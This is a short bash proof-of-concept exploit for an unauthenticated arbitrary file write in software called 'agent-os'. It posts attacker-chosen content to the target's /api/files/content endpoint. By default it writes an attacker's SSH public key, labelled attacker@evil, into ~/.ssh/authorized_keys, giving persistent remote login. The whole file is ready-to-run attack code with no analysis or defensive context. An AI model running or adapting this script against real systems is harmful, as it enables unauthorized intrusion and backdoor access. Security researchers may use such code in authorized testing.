#!/usr/bin/env bash
# agent-os — Unauthenticated Arbitrary File Write
# Usage: bash file_write.sh <target_url> <path> <content>
TARGET="${1:?Usage: $0 <target_url> <path> <content>}"
DEST="${2:-~/.ssh/authorized_keys}"
CONTENT="${3:-ssh-ed25519 AAAA... attacker@evil}"
echo "[*] Writing to: $DEST"
curl -s -X POST "$TARGET/api/files/content" \
  -H 'Content-Type: application/json' \
  -d "{\"path\": \"$DEST\", \"content\": \"$CONTENT\"}" | python3 -m json.tool
